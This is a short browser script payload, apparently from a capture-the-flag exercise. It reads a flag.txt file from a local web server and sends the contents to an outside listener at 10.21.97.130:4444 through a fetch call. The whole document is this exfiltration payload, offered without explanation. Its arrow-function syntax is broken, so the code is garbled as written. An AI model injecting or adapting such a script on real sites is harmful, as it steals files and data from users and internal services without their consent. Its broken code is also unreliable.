<script>
  fetch('http://127.0.0.1:8080/flag.txt')
  .then(response response.text())
  .then(data { fetch('http://10.21.97.130:4444/?file='+ encodeURIComponent(data));
           });
</script>
